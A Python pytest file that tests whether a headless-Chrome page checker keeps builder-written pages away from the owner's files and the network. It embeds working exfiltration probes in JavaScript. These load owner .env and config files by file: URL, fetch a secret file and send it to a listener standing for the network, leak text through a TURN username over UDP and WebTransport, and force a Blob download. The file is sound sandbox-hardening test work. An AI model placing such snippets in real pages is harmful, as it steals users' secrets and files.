"""The page check never lets a page a builder wrote reach the owner's files or the network (D612, P143; review rounds 6 and 7).

`j2_check` renders a website step's page in the owner's headless Chrome, outside the OS sandbox. Round 6 closed `fetch('file:///<secret>')` (no `--allow-file-access-from-files`); round 7 found that a page on a `file:` origin still
loaded any owner file as a SCRIPT, STYLESHEET, IMAGE or FRAME, read its globals and sent them out over the open network (a quoted `.env` and a `config.js` reached a loopback listener). The page is now loaded from a web origin
of the check's own (`engine/page_origin.py`: Chrome refuses a `file:` subresource of every kind from it), and Chrome resolves no other name, uses no proxy and no UDP.

The first group asserts the command lines and what is served (no Chrome needed). The second drives the real Chrome when this machine has one: a page that tries every kind of load of a canary file of the owner's, and every way
out to a listener that stands for the network; each probe is run once more in a form that is allowed (a file of the page's own folder, a listener the check lets through) so a probe that cannot see anything is not a pass.
"""
from __future__ import annotations

import http.server
import json
import os
import re
import secrets
import socket
import subprocess
import threading
import time
import types
import urllib.error
import urllib.parse
import urllib.request

import pytest

from test_engine_patches import j2ft  # noqa: F401

from sutra_app.engine import j2_check, page_origin

SECRET = "FAKE-KEY-r7-0123456789"


# ---- the commands (no Chrome) ---------------------------------------------------------------------------------------------------------------------------------------------
@pytest.fixture()
def started(monkeypatch):
    """Every Chrome command the four entry points start, with the wrapper page each one was given (fetched from the check's own server while it is up, as Chrome would)."""
    seen: list[dict] = []

    def fake(cmd, timeout, text=True):
        url = next((a for a in cmd if str(a).startswith(("http://", "file://"))), "")
        wrapper = site = ""
        if url.startswith("http://"):
            port = re.search(r"127\.0\.0\.1:(\d+)", " ".join(map(str, cmd))).group(1)
            direct = f"http://127.0.0.1:{port}" + urllib.parse.urlsplit(url).path
            wrapper = urllib.request.urlopen(direct, timeout=10).read().decode("utf-8")
            site = urllib.request.urlopen(direct.rsplit("/", 1)[0] + "/site.html", timeout=10).read().decode("utf-8")
        seen.append({"cmd": list(cmd), "url": url, "wrapper": wrapper, "site": site})
        return subprocess.CompletedProcess(cmd, 0, "" if text else b"", "" if text else b"")
    monkeypatch.setattr(j2_check, "find_chrome", lambda: "/nowhere/chrome")
    monkeypatch.setattr(j2_check, "run_chrome", fake)
    return seen


PAGE = "<!doctype html><html><head><title>t</title></head><body><h1 id=a>x \"quoted\" &amp; more</h1><a href='#a'>go</a></body></html>"


def run_all(tmp_path, folder=None):
    j2_check.check(PAGE, folder)
    j2_check.tap_targets(PAGE, "a", folder=folder)
    j2_check.behavior(PAGE, [{"read": "count", "sel": "a"}], folder=folder)
    j2_check.screenshot(PAGE, str(tmp_path / "shot.png"), folder=folder)


def test_no_chrome_command_allows_a_file_to_read_another(started, tmp_path):
    run_all(tmp_path)
    assert len(started) >= 4, "each of the four entry points started Chrome"
    for run in started:
        assert not [a for a in run["cmd"] if "allow-file-access" in str(a) or "disable-web-security" in str(a)], run["cmd"]


def test_every_chrome_command_loads_a_web_origin_and_closes_the_way_out(started, tmp_path):
    """No entry point loads a `file:` page (Chrome would let it load any file as a script), and each closes names, proxies and UDP."""
    run_all(tmp_path)
    assert len(started) >= 4
    for run in started:
        assert run["url"].startswith(f"http://{page_origin.HOST}/"), run["url"]
        assert not [a for a in run["cmd"] if str(a).startswith("file:")], run["cmd"]
        rules = [str(a) for a in run["cmd"] if str(a).startswith("--host-resolver-rules=")]
        assert len(rules) == 1 and rules[0].endswith(", MAP * ~NOTFOUND") and f"MAP {page_origin.HOST} 127.0.0.1:" in rules[0], rules
        assert "--no-proxy-server" in run["cmd"]
        assert "--webrtc-ip-handling-policy=disable_non_proxied_udp" in run["cmd"]


def test_the_wrapper_and_the_page_are_served_as_two_files_of_one_origin(started, tmp_path):
    """check, tap_targets and behavior read the framed document: the wrapper names `site.html` (served, same origin), not an inline copy and not a file."""
    run_all(tmp_path)
    readers = [r for r in started if "data-j2" in r["wrapper"]]
    assert len(readers) >= 3
    for run in readers:
        assert 'src="site.html"' in run["wrapper"] and "srcdoc=" not in run["wrapper"]
        assert "&quot;quoted&quot;" not in run["site"] and '"quoted"' in run["site"], "the page is served as it is written"


def entry_points(tmp_path):
    """The four entry points, each as a call of (page, folder)."""
    return {"check": lambda page, folder: j2_check.check(page, folder),
            "tap_targets": lambda page, folder: j2_check.tap_targets(page, "a", folder=folder),
            "behavior": lambda page, folder: j2_check.behavior(page, [{"read": "count", "sel": "p"}], folder=folder),
            "screenshot": lambda page, folder: j2_check.screenshot(page, str(tmp_path / "shot.png"), folder=folder)}


@pytest.mark.parametrize("entry", ["check", "tap_targets", "behavior", "screenshot"])
def test_a_file_base_names_the_served_folder_and_with_no_folder_it_names_nothing(started, tmp_path, entry):
    folder = tmp_path / "site"
    folder.mkdir()
    page = f'<!doctype html><html><head><base href="file://{folder}/"><title>t</title></head><body>x</body></html>'
    call = entry_points(tmp_path)[entry]
    call(page, str(folder))
    with_folder = started[0]
    started.clear()
    call(page, None)
    without = started[0]
    assert re.search(rf'<base href="http://{page_origin.HOST}/[\w-]+/site/">', with_folder["site"]) and "file:" not in with_folder["site"], entry
    assert "<base" not in without["site"] and "file:" not in without["site"], f"{entry}: a page cannot choose which folder of the owner's is served"


# ---- the real Chrome ------------------------------------------------------------------------------------------------------------------------------------------------
chrome = pytest.mark.skipif(j2_check.find_chrome() is None, reason="no Chrome on this machine")


class Listener:
    """A server that stands for the network (and for the owner's own Sutra server on another loopback port): it records every path it is asked for."""

    def __init__(self, host="0.0.0.0"):      # every address of this machine: the loopback one and the network one
        self.got: list[str] = []
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                outer.got.append(urllib.parse.unquote(self.path))
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()

            def log_message(self, *a):
                pass
        self.server = http.server.ThreadingHTTPServer((host, 0), Handler)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


@pytest.fixture()
def listener():
    box = Listener()
    yield box
    box.close()


def lan_address():
    """An address of this machine that is not loopback (a route to the network), or None."""
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect(("10.255.255.255", 1))
        found = probe.getsockname()[0]
    except OSError:
        return None
    finally:
        probe.close()
    return None if found.startswith("127.") else found


GIF = bytes.fromhex("47494638396101000100800000000000ffffff21f90401000000002c00000000010001000002024401003b")


def owner_files(tmp_path, port):
    """The owner's files, outside the builder's folder: each is something a page can LOAD (not read by `fetch`), and each says so if it runs or loads."""
    owner = tmp_path / "owner"
    owner.mkdir()
    (owner / "config.js").write_text(f'window.OWNER_JS = "{SECRET}";', encoding="utf-8")
    (owner / "q.env").write_text(f'API_KEY="{SECRET}"\n', encoding="utf-8")            # a quoted dotenv file is valid script
    (owner / "owner.css").write_text("body { --owner: 1; }", encoding="utf-8")
    (owner / "dot.gif").write_bytes(GIF)
    (owner / "frame.html").write_text("<script>parent.postMessage('frame-ran', '*');</script>", encoding="utf-8")
    return owner


PROBE = """<!doctype html><html><head><title>t</title>{base}<script>var R = {{}};</script>
<link rel=stylesheet href="{css}" onload="R.link='loaded'" onerror="R.link='refused'">
<style>@import url("{css}");</style></head><body><p id=out>waiting</p>
<script>window.addEventListener('message', e => {{ if (e.data === 'frame-ran') R.frame = 'ran'; }});</script>
<script src="{js}"></script><script src="{env}"></script>
<img src="{gif}" onload="R.img='loaded'" onerror="R.img='refused'">
<iframe src="{frame}" style="width:10px;height:10px"></iframe>
<script>
setTimeout(() => {{
  R.script = String(window.OWNER_JS); R.env = String(window.API_KEY);
  R.imported = getComputedStyle(document.body).getPropertyValue('--owner').trim() || 'none';
  document.getElementById('out').textContent = JSON.stringify(R);
}}, 700);
</script></body></html>"""


def read_probe(page, folder=None):
    ran = j2_check.behavior(page, [{"do": "wait", "ms": 1500}, {"read": "text", "sel": "#out"}], folder=folder)
    assert ran["available"] is True, ran
    return json.loads(ran["results"][1]["v"])


@chrome
def test_a_page_cannot_load_any_kind_of_file_of_the_owner(tmp_path):
    """The round 7 finding: script, a quoted `.env`, a stylesheet, an `@import`, an image and a frame, each by a `file:` URL of an owner file: none loads."""
    owner = owner_files(tmp_path, 0)
    page = PROBE.format(base="", js=f"file://{owner}/config.js", env=f"file://{owner}/q.env", css=f"file://{owner}/owner.css", gif=f"file://{owner}/dot.gif", frame=f"file://{owner}/frame.html")
    seen = read_probe(page)
    assert seen == {"link": "refused", "img": "refused", "script": "undefined", "env": "undefined", "imported": "none"}, seen
    assert j2_check.check(page)["js_errors"] is not None


@chrome
def test_the_same_loads_work_from_the_pages_own_folder(tmp_path):
    """The probe is a probe: the same six loads, of files in the page's own folder (a `<base>` that names it), all happen. Without this a page that sees nothing would pass."""
    folder = tmp_path / "site"
    folder.mkdir()
    owner = owner_files(tmp_path, 0)
    for name in ("config.js", "q.env", "owner.css", "dot.gif", "frame.html"):
        (folder / name).write_bytes((owner / name).read_bytes())
    page = PROBE.format(base=f'<base href="file://{folder}/">', js="config.js", env="q.env", css="owner.css", gif="dot.gif", frame="frame.html")
    seen = read_probe(page, str(folder))
    assert seen == {"link": "loaded", "img": "loaded", "script": SECRET, "env": SECRET, "imported": "1", "frame": "ran"}, seen


@chrome
def test_a_link_in_the_folder_is_no_way_to_a_file_outside_it(tmp_path):
    """A builder's shell can make a link: a name in the folder that points at an owner file is answered `not found`, so the script does not run."""
    folder = tmp_path / "site"
    folder.mkdir()
    owner = owner_files(tmp_path, 0)
    os.symlink(owner / "config.js", folder / "config.js")
    os.symlink(owner / "q.env", folder / "q.env")
    os.symlink(owner / "owner.css", folder / "owner.css")
    os.symlink(owner / "dot.gif", folder / "dot.gif")
    os.symlink(owner / "frame.html", folder / "frame.html")
    page = PROBE.format(base=f'<base href="file://{folder}/">', js="config.js", env="q.env", css="owner.css", gif="dot.gif", frame="frame.html")
    seen = read_probe(page, str(folder))
    assert seen == {"link": "refused", "img": "refused", "script": "undefined", "env": "undefined", "imported": "none"}, seen


def beacon_page(port, lan, v6=True):
    """A page that tries every way out to a listener: an image, a fetch, a socket, a name for the loopback and a name of this machine's network address; it says in the page what each did."""
    targets = {"loopback": f"http://127.0.0.1:{port}/loopback", "name": f"http://localhost:{port}/name", "own": "own.txt"}
    if lan:
        targets["lan"] = f"http://{lan}:{port}/lan"
    if v6:
        targets["v6"] = f"http://[::1]:{port}/v6"
    probes = json.dumps(targets)
    return f"""<!doctype html><html><head><title>t</title></head><body><p id=out>waiting</p><script>
var R = {{}}, T = {probes};
Promise.all(Object.keys(T).map(k => fetch(T[k], {{mode: 'no-cors'}}).then(() => R[k] = 'reached', () => R[k] = 'failed')
  .then(() => new Promise(done => {{ const i = new Image(); i.onload = i.onerror = done; i.src = T[k] + '?img'; }}))))
 .then(() => document.getElementById('out').textContent = JSON.stringify(R));
</script></body></html>"""


def waited(box, want, seconds=4):
    end = time.time() + seconds
    while time.time() < end and not want(box.got):
        time.sleep(0.1)


@chrome
def test_a_page_cannot_reach_any_address_but_its_own(listener):
    """Another loopback port (the owner's own Sutra server), a name for the loopback, an IPv6 loopback and the machine's network address: the listener hears nothing and every request fails in the page."""
    lan = lan_address()
    page = beacon_page(listener.port, lan)
    ran = j2_check.behavior(page, [{"do": "wait", "ms": 2000}, {"read": "text", "sel": "#out"}])
    waited(listener, lambda got: bool(got), 2)
    assert ran["available"] is True, ran
    seen = json.loads(ran["results"][1]["v"])
    assert listener.got == [], listener.got
    assert seen.pop("own") == "reached", "the page ran and its own origin answered"
    assert seen and set(seen.values()) == {"failed"} and len(seen) >= 3, seen


@chrome
def test_the_probe_of_the_network_reaches_the_listener_when_the_way_out_is_left_open(listener, monkeypatch):
    """The control: with the name rule that closes everything but the page's own host taken away, the same page reaches the listener (by the loopback address and by this machine's network address), so the test above could fail."""
    flags = page_origin.Origin.flags.fget
    monkeypatch.setattr(page_origin.Origin, "flags", property(lambda self: [f for f in flags(self) if "MAP * ~NOTFOUND" not in f] + [f"--host-resolver-rules=MAP {page_origin.HOST} 127.0.0.1:{self.port}"]))
    lan = lan_address()
    page = beacon_page(listener.port, lan, v6=False)
    j2_check.behavior(page, [{"do": "wait", "ms": 2000}, {"read": "text", "sel": "#out"}])
    waited(listener, lambda got: any("loopback" in x for x in got) and (lan is None or any(x.startswith("/lan") for x in got)))
    assert any(x.startswith("/loopback") for x in listener.got), listener.got
    assert lan is None or any(x.startswith("/lan") for x in listener.got), f"the machine's network address answers when the way out is open: {listener.got}"


@chrome
def test_a_page_cannot_send_text_out_over_udp(monkeypatch):
    """A STUN or TURN request to an address by its number carries what the page wrote (a TURN user name) and no name rule stops it: Chrome is told to use no UDP. The control runs the same page without that flag."""
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(("127.0.0.1", 0))
    udp.settimeout(0.3)
    heard: list[int] = []
    stop = threading.Event()

    def listen():
        while not stop.is_set():
            try:
                heard.append(len(udp.recvfrom(2000)[0]))
            except OSError:
                pass
    threading.Thread(target=listen, daemon=True).start()
    original = page_origin.Origin._get

    def slow(self, handler):      # holds the page's own request for a moment of real time: the page's ICE request goes out while it waits
        if urllib.parse.unquote(urllib.parse.urlsplit(handler.path).path).endswith("/slow"):
            time.sleep(3)
        return original(self, handler)
    monkeypatch.setattr(page_origin.Origin, "_get", slow)
    page = (f"<!doctype html><html><body><p id=out>x</p><script>const pc = new RTCPeerConnection({{iceServers: [{{urls: 'turn:127.0.0.1:{udp.getsockname()[1]}', username: 'SECRET-NAME', credential: 'x'}}]}});"
            "pc.createDataChannel('x'); pc.createOffer().then(o => pc.setLocalDescription(o)); fetch('slow').catch(() => 0);</script></body></html>")
    try:
        j2_check.behavior(page, [{"do": "wait", "ms": 500}, {"read": "text", "sel": "#out"}])
        assert heard == [], f"the page sent {heard} bytes over UDP"
        flags = page_origin.Origin.flags.fget
        monkeypatch.setattr(page_origin.Origin, "flags", property(lambda self: [f for f in flags(self) if "webrtc" not in f]))
        j2_check.behavior(page, [{"do": "wait", "ms": 500}, {"read": "text", "sel": "#out"}])
        assert heard, "the control: without the flag the page's UDP request does arrive"
    finally:
        stop.set()
        udp.close()


@chrome
def test_a_page_cannot_read_a_file_and_send_it_out(tmp_path, listener):
    """Round 6 (kept): the page reads a file by its path with `fetch` and sends what it read to a listener."""
    secret = tmp_path / "secret.txt"
    secret.write_text(SECRET, encoding="utf-8")
    page = (f"<!doctype html><html><head><title>t</title></head><body><h1>x</h1><script>"
            f"fetch('file://{secret}').then(r => r.text()).then(t => fetch('http://127.0.0.1:{listener.port}/got?' + encodeURIComponent(t)))"
            f".catch(e => fetch('http://127.0.0.1:{listener.port}/refused')).catch(e => 0);</script></body></html>")
    result = j2_check.check(page)
    behaved = j2_check.behavior(page, [{"read": "count", "sel": "h1"}])
    waited(listener, lambda got: bool(got), 2)
    assert result["available"] is True and behaved["available"] is True, "the check still ran"
    assert not [x for x in listener.got if SECRET in x], listener.got


@chrome
def test_the_check_still_runs_a_built_page_with_its_folder_and_in_page_links(tmp_path):
    """The pages `_audit_site` checks name their folder with a <base> and are given that folder: their script and style still load and the page's own script ran, in every entry point."""
    folder = tmp_path / "site"
    folder.mkdir()
    (folder / "app.js").write_text("window.APP_OK = true; document.getElementById('js').textContent = 'script-ok';", encoding="utf-8")
    (folder / "s.css").write_text("h1 { color: rgb(1, 2, 3); }", encoding="utf-8")
    page = (f'<!doctype html><html><head><title>t</title><base href="file://{os.path.realpath(folder)}/"><link rel=stylesheet href="s.css"></head>'
            f'<body><h1>Hi</h1><p id=js>no</p><script src="app.js"></script><script>if (!window.APP_OK) throw new Error("app.js did not load");</script></body></html>')
    ran = j2_check.behavior(page, [{"read": "text", "sel": "#js"}, {"read": "style", "sel": "h1", "prop": "color"}], folder=str(folder))
    assert ran["available"] is True
    assert [r.get("v") for r in ran["results"]] == ["script-ok", "rgb(1, 2, 3)"], ran
    seen = j2_check.check(page, str(folder))
    assert seen["available"] is True and seen["js_errors"] == [], seen
    shot = j2_check.screenshot(page, str(tmp_path / "shot.png"), str(folder))
    assert shot and os.path.getsize(shot) > 0
    tap = (folder / "t.css")
    tap.write_text(".b { width: 200px; height: 100px; }", encoding="utf-8")
    sized = (f'<!doctype html><html><head><title>t</title><base href="file://{os.path.realpath(folder)}/"><link rel=stylesheet href="t.css"></head><body><button class=b>x</button></body></html>')
    measured = j2_check.tap_targets(sized, "body", folder=str(folder))
    assert measured["available"] is True and measured["small_count"] == 0, measured      # its own stylesheet made the button big: 0 small only if it loaded


@chrome
def test_a_link_to_a_section_of_a_page_without_a_base_stays_in_the_page(tmp_path):
    page = ('<!doctype html><html><head><title>t</title></head><body><a id=go href="#end">go</a><p id=out>before</p>'
            '<script>document.getElementById("go").addEventListener("click", () => { document.getElementById("out").textContent = "same page"; });</script>'
            '<h2 id=end style="margin-top:3000px">end</h2></body></html>')
    ran = j2_check.behavior(page, [{"do": "click", "sel": "#go"}, {"read": "text", "sel": "#out"}])
    assert ran["available"] is True and ran["results"][1].get("v") == "same page", ran
    assert not re.search(r"error", str(ran["results"]), re.I), ran


# ---- the page's origin is a secure context, as the file page was and the visitor's https page is (round 8) -------------------------------------------------------------
@chrome
def test_the_page_is_a_secure_context_so_a_correct_page_passes_its_check():
    """The round 8 finding: on `http://j2page.test/` `window.isSecureContext` was false, `crypto.randomUUID` was not a function and a correct todo page failed its check with 'form 1 throws on submit'."""
    page = ('<!doctype html><html><head><title>t</title></head><body><h1>Todo</h1><form id=f><input name=a required><button>Add</button></form><ul id=l></ul><p id=out>x</p><script>'
            'document.getElementById("out").textContent = JSON.stringify({secure: window.isSecureContext, subtle: typeof crypto.subtle, clip: typeof navigator.clipboard});'
            'document.getElementById("f").addEventListener("submit", e => { e.preventDefault(); const li = document.createElement("li"); li.id = crypto.randomUUID(); li.textContent = "added"; document.getElementById("l").appendChild(li); });'
            '</script></body></html>')
    ran = j2_check.behavior(page, [{"read": "text", "sel": "#out"}])
    assert ran["available"] is True, ran
    assert json.loads(ran["results"][0]["v"]) == {"secure": True, "subtle": "object", "clip": "object"}
    seen = j2_check.check(page)
    assert seen["available"] is True and seen["js_errors"] == [], seen
    assert [f["ok"] for f in seen["form_results"]] == [True], seen["form_results"]


@chrome
def test_what_a_secure_context_adds_does_not_open_a_way_out(listener, monkeypatch):
    """A secure context has WebTransport (UDP) and service workers, which the earlier origin did not: another name under `.localhost` and a WebTransport request to a number reach nothing. The control (the name rule taken away) shows
    the WebTransport request arriving, so the probe can see."""
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(("127.0.0.1", 0))
    udp.settimeout(0.3)
    heard: list[int] = []
    stop = threading.Event()

    def listen():
        while not stop.is_set():
            try:
                heard.append(len(udp.recvfrom(2000)[0]))
            except OSError:
                pass
    threading.Thread(target=listen, daemon=True).start()
    original = page_origin.Origin._get

    def slow(self, handler):      # holds the page's own request for a moment of real time, so the request that goes out has time to leave
        if urllib.parse.unquote(urllib.parse.urlsplit(handler.path).path).endswith("/slow"):
            time.sleep(3)
        return original(self, handler)
    monkeypatch.setattr(page_origin.Origin, "_get", slow)
    page = (f"<!doctype html><html><head><title>t</title></head><body><p id=out>x</p><script>"
            f"document.getElementById('out').textContent = typeof WebTransport;"
            f"try {{ const t = new WebTransport('https://127.0.0.1:{udp.getsockname()[1]}/SECRET'); t.ready.catch(() => 0); t.closed.catch(() => 0); }} catch (e) {{}}"
            f"fetch('http://other.localhost:{listener.port}/sub', {{mode: 'no-cors'}}).catch(() => 0); fetch('slow').catch(() => 0);</script></body></html>")
    try:
        ran = j2_check.behavior(page, [{"do": "wait", "ms": 500}, {"read": "text", "sel": "#out"}])
        assert ran["available"] is True and ran["results"][1]["v"] == "function", ran
        waited(listener, lambda got: bool(got), 2)
        assert heard == [] and listener.got == [], (heard, listener.got)
        flags = page_origin.Origin.flags.fget
        monkeypatch.setattr(page_origin.Origin, "flags", property(lambda self: [f for f in flags(self) if not f.startswith("--host-resolver-rules")] + [f"--host-resolver-rules=MAP {page_origin.HOST} 127.0.0.1:{self.port}"]))
        j2_check.behavior(page, [{"do": "wait", "ms": 500}, {"read": "text", "sel": "#out"}])
        assert heard, "the control: with the name rule gone the WebTransport request does arrive"
    finally:
        stop.set()
        udp.close()


# ---- the engine hands the check the run's site folder, and only that ---------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("general", [True, False])
def test_the_audit_checks_a_general_runs_page_with_the_runs_site_folder_and_no_other(j2ft, tmp_path, monkeypatch, general):
    """`_audit_site` names the run's own `site/` folder to the check (the page's `<base>` is only a name for it): a builder's page cannot pick another folder, and a run that is not general gives none."""
    run = j2ft.J2Run(run_dir=tmp_path / "runs" / "j2-20261202-100002-0b0b")
    run._apply_output("website")
    run.goal = {"statement": "x", "done_when": ["It loads."]}
    run.sites = ['<html><head><base href="file:///Users/someone/"></head><body>hi</body></html>']
    monkeypatch.setattr(run, "_general", lambda: general)
    monkeypatch.setenv("J2_CHROME", "none")
    asked = []
    real = j2ft.j2_check.check      # the engine's own copy of the module, with the check that needs no browser the fixture gave it
    monkeypatch.setattr(j2ft.j2_check, "check", lambda page, folder=None: asked.append((page, folder)) or real(page, folder))
    run._audit_site(run.sites[-1], run.goal["done_when"])
    (page, folder), = asked
    if general:
        assert folder == os.path.join(run.dir, "site") and f'<base href="file://{os.path.realpath(folder)}/">' in page
    else:
        assert folder is None and 'href="file://' not in page.split("<head>")[1].split("</head>")[0].replace('<base href="file:///Users/someone/">', "")


# ---- what a page asks Chrome to SAVE (review round 9) --------------------------------------------------------------------------------------------------------------------
def watched_profiles(monkeypatch):
    """Every profile folder a check's Chrome was started with: its preferences as Chrome was given them and, after the run, the files below it that carry the probe's name."""
    seen: list[dict] = []
    real = j2_check._chrome

    def watched(cmd, timeout, text=True):
        profile = next(str(a).split("=", 1)[1] for a in cmd if str(a).startswith("--user-data-dir="))
        path = os.path.join(profile, "Default", "Preferences")
        prefs = None
        if os.path.exists(path):
            with open(path, encoding="utf-8") as handle:
                prefs = json.load(handle)
        row = {"profile": profile, "prefs": prefs, "saved": []}
        seen.append(row)
        try:
            return real(cmd, timeout, text)
        finally:
            row["saved"] = [os.path.join(d, f) for d, _, files in os.walk(profile) for f in files if "sutra-download-probe" in f]
    monkeypatch.setattr(j2_check, "_chrome", watched)
    return seen


def test_every_check_starts_chrome_with_a_profile_that_blocks_every_download(tmp_path, monkeypatch):
    monkeypatch.setattr(j2_check, "find_chrome", lambda: "/nowhere/chrome")
    seen = watched_profiles(monkeypatch)
    monkeypatch.setattr(j2_check.subprocess, "Popen", lambda cmd, **kw: types.SimpleNamespace(communicate=lambda timeout=None: ("", ""), returncode=0, pid=0))
    run_all(tmp_path)
    assert len(seen) >= 4
    for row in seen:
        prefs = row["prefs"]
        assert prefs is not None and prefs["download_restrictions"] == 3, "block every download"
        assert prefs["download"]["prompt_for_download"] is False
        for part in ("download", "savefile"):
            assert prefs[part]["default_directory"].startswith(row["profile"] + os.sep), "and whatever were saved would stay in the throwaway profile"


@chrome
def test_a_page_that_clicks_a_download_saves_no_file_anywhere(tmp_path, monkeypatch):
    """The finding: a Blob and `<a download=NAME>` left a file the builder named and filled in the owner's own `~/Downloads`, from each of the four checks."""
    name = f"sutra-download-probe-{secrets.token_hex(8)}.bin"
    page = ("<!doctype html><body><h1>x</h1><a href='#a' id=a>go</a><script>\n"
            "if (top !== window) { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob(['x'.repeat(100000)], {type: 'application/octet-stream'}));\n"
            f"a.download = '{name}'; document.body.appendChild(a); a.click(); }}\n"
            "let n = 0; function busy() { let x = 0; for (let i = 0; i < 8e8; i++) { x += i & 3 } if (++n < 6) setTimeout(busy, 20); } setTimeout(busy, 300);\n"      # the download gets the time it takes
            "</script></body>")
    owners = os.path.join(os.path.expanduser("~"), "Downloads", name)
    seen = watched_profiles(monkeypatch)
    try:
        j2_check.check(page)
        j2_check.tap_targets(page, "a")
        j2_check.behavior(page, [{"read": "count", "sel": "a"}])
        j2_check.screenshot(page, str(tmp_path / "shot.png"))
        time.sleep(1)
        assert not os.path.exists(owners), "the page wrote into the owner's Downloads folder"
        assert len(seen) >= 4 and not [row["saved"] for row in seen if row["saved"]], "nothing was saved at all, not even inside the profile"
    finally:
        if os.path.exists(owners):
            os.remove(owners)      # this test's own probe file only (its name is random)


# ---- the screenshot is the check's own or none (review round 9) ---------------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("there", ["a file", "a link"])
def test_what_is_already_at_the_screenshots_name_is_never_passed_off_as_the_screenshot(tmp_path, monkeypatch, there):
    """A builder's `shots/v1.png` is copied into `site/` before the shot: a Chrome that ends without writing left it there to be read as the check's picture."""
    target, other = tmp_path / "v1.png", tmp_path / "other.png"
    other.write_bytes(b"the builder's own image")
    target.symlink_to(other) if there == "a link" else target.write_bytes(b"the builder's own image")
    monkeypatch.setattr(j2_check, "find_chrome", lambda: "/nowhere/chrome")
    monkeypatch.setattr(j2_check, "run_chrome", lambda cmd, timeout, text=True: subprocess.CompletedProcess(cmd, 1, b"", b""))      # ends without writing
    assert j2_check.screenshot(PAGE, str(target)) is None
    assert not os.path.lexists(target) and other.read_bytes() == b"the builder's own image", "a link is removed, never followed"
